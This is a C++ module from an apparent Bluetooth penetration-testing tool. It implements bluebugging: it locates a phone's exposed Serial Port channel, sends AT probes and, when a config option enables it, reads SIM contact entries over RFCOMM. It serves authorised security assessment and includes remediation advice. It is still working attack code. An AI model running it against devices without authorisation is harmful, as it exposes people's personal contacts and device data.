#include "core/bt.h"
#include "core/config.h"
#include "core/module.h"

#include <algorithm>
#include <cctype>
#include <sstream>
#include <unistd.h>

namespace {
using namespace blueboy;

std::string tidy(std::string s) {
  for (char &c : s) {
    if (c == '\r' || c == '\n')
      c = ' ';
  }
  while (!s.empty() && s.back() == ' ')
    s.pop_back();
  if (s.size() > 200)
    s = s.substr(0, 200) + "...";
  return s;
}

/// Bluebugging: reach the peer's AT command interpreter through an exposed
/// Serial Port profile channel and read device information. Contact reading is
/// opt-in through [bluebug] read_contacts.
class Bluebug : public Module {
public:
  std::string name() const override { return "bluebug"; }
  std::string category() const override { return "offensive"; }
  std::string description() const override {
    return "AT command access over an exposed RFCOMM serial channel";
  }
  std::string requirements() const override {
    return "exposed SPP channel, lab authorisation";
  }
  bool offensive() const override { return true; }
  std::string impact() const override {
    return "Sends AT commands to the peer's modem/phone. Can read identifiers, "
           "and with read_contacts enabled, the SIM/phone contact list.";
  }
  std::vector<std::string> option_help() const override {
    return {"--channel <n>     RFCOMM channel override (default: SPP from SDP)"};
  }
  bool needs_bond(const ModuleContext &ctx) const override {
    if (ctx.opt_int("channel", 0) > 0)
      return true;
    if (ctx.config && ctx.config->get_int("bluebug", "channel", 0) > 0)
      return true;
    std::string err;
    for (const auto &svc : bt::sdp_services(ctx.target, err))
      if (std::find(svc.classes.begin(), svc.classes.end(), 0x1101) !=
          svc.classes.end())
        return true;
    return false;
  }

  ModuleResult run(const ModuleContext &ctx) override {
    ModuleResult r;

    // Only the Serial Port profile carries a modem AT interpreter. HFP exposes
    // an RFCOMM channel too, but it speaks the handsfree command set (+BRSF,
    // AT+CIND...), so treating the first RFCOMM channel as "the modem" reports
    // a false positive on every phone with a headset profile.
    int channel = ctx.opt_int("channel",
                              ctx.config->get_int("bluebug", "channel", 0));
    const bool forced_channel = channel > 0 && !ctx.opt("channel").empty();
    if (forced_channel)
      r.add("RFCOMM channel supplied on the command line: " +
            std::to_string(channel) + " (SDP lookup skipped)");
    if (channel == 0) {
      std::string err;
      std::string others;
      const auto services = bt::sdp_services(ctx.target, err);
      for (const auto &svc : services) {
        if (svc.rfcomm_channel <= 0)
          continue;
        const bool serial =
            std::find(svc.classes.begin(), svc.classes.end(), 0x1101) !=
            svc.classes.end();
        if (serial) {
          channel = svc.rfcomm_channel;
          r.add("SDP advertised Serial Port (SPP) channel " +
                std::to_string(channel) +
                (svc.name.empty() ? "" : " (" + svc.name + ")"));
          break;
        }
        others += (others.empty() ? "" : ", ") +
                  std::string(svc.name.empty() ? "unnamed service" : svc.name) +
                  " ch " + std::to_string(svc.rfcomm_channel);
      }
      if (channel == 0) {
        // SDP that never answered is not a device without SPP. Concluding
        // "not vulnerable" here reported every adapter-down run as a clean
        // phone, which is the one mistake this tool must not make.
        if (services.empty() && !err.empty()) {
          r.summary = "SDP unreadable on " + ctx.target +
                      "; serial-channel exposure unknown";
          r.conclude(Verdict::Inconclusive,
                     "the peer's SDP database could not be read (" + err +
                         "), so SPP exposure was not measured");
          r.advise("Confirm the peer answers SDP (powered, in range) before "
                   "concluding it exposes no serial channel");
          return r;
        }
        r.summary = "No Serial Port (SPP) channel advertised by " + ctx.target;
        r.conclude(Verdict::NotVulnerable,
                   "no SPP channel is advertised, so no AT interpreter is "
                   "reachable");
        if (!others.empty())
          r.add("Other RFCOMM channels present: " + others +
                " (HFP, OBEX and AVRCP channels are not modem interpreters)");
        if (!err.empty())
          r.add(err);
        r.advise("Bluebugging needs an exposed Serial Port profile; most "
                 "modern phones no longer expose one");
        r.advise("Set [bluebug] channel explicitly only for a service you have "
                 "confirmed speaks AT");
        return r;
      }
    }

    int sock = -1;
    if (!bt::rfcomm_connect(ctx.target, channel,
                            ctx.config->get_int("bluebug", "timeout_ms", 8000),
                            sock)) {
      r.summary = "Could not open RFCOMM channel " + std::to_string(channel);
      r.conclude(Verdict::Inconclusive,
                 forced_channel
                     ? "the channel supplied with --channel did not open (auth "
                       "or range), so AT access is unconfirmed"
                     : "SPP is advertised but the channel did not open (auth "
                       "or range), so AT access is unconfirmed");
      r.add("Connect failed or timed out; the channel may need authentication");
      r.advise("A channel that requires pairing is not bluebuggable without "
               "valid link keys");
      return r;
    }

    bool modem = false;
    const char *probes[] = {"AT\r\n", "ATI\r\n", "AT+CGMI\r\n", "AT+CGMM\r\n"};
    for (const char *p : probes) {
      if (!bt::rfcomm_send(sock, p))
        break;
      const std::string reply = tidy(bt::rfcomm_read(sock, 1500));
      std::string upper = reply;
      for (char &c : upper)
        c = static_cast<char>(std::toupper(static_cast<unsigned char>(c)));
      if (upper.find("OK") != std::string::npos ||
          upper.find("ERROR") != std::string::npos)
        modem = true;
      r.add(std::string("> ") + tidy(p) + "  =>  " +
            (reply.empty() ? "(no answer)" : reply));
    }

    r.success = modem;
    r.summary = modem
                    ? "RFCOMM channel " + std::to_string(channel) +
                          " answered like a modem AT interpreter"
                    : "RFCOMM channel " + std::to_string(channel) +
                          " opened but returned no modem AT answer";
    r.conclude(modem ? Verdict::Vulnerable
                     : Verdict::NotVulnerable,
               modem ? "the SPP channel answered AT with OK/ERROR"
                     : "the channel opened but returned no AT interpreter");

    if (!modem) {
      ::close(sock);
      r.add("The channel accepted a connection but did not answer AT with "
            "OK/ERROR: profile channels (HFP, OBEX, AVRCP) use their own "
            "framing and are not bluebuggable");
      r.advise("Do not report this as AT access; confirm the channel with an "
               "SPP-capable target first");
      return r;
    }

    if (ctx.config->get_bool("bluebug", "read_contacts", false)) {
      bt::rfcomm_send(sock, "AT+CPBS=\"SM\"\r\n");
      bt::rfcomm_read(sock, 1500);
      bt::rfcomm_send(sock, "AT+CPBR=1,10\r\n");
      const std::string book = bt::rfcomm_read(sock, 3000);
      r.add("Contact query (first 10 entries): " +
            (book.empty() ? std::string("(no answer)") : tidy(book)));
      r.advise("Delete the exported entries from your report unless the RoE "
               "explicitly requires them");
    } else {
      r.add("Contact read disabled ([bluebug] read_contacts = false)");
    }

    ::close(sock);

    r.advise("Disable Serial Port profile on devices that do not need it");
    r.advise("Require authentication and encryption on every RFCOMM service");
    r.advise("An AT prompt on a production device is a finding on its own: "
             "report it even when no data is read");
    return r;
  }
};

REGISTER_MODULE(Bluebug);
} // namespace
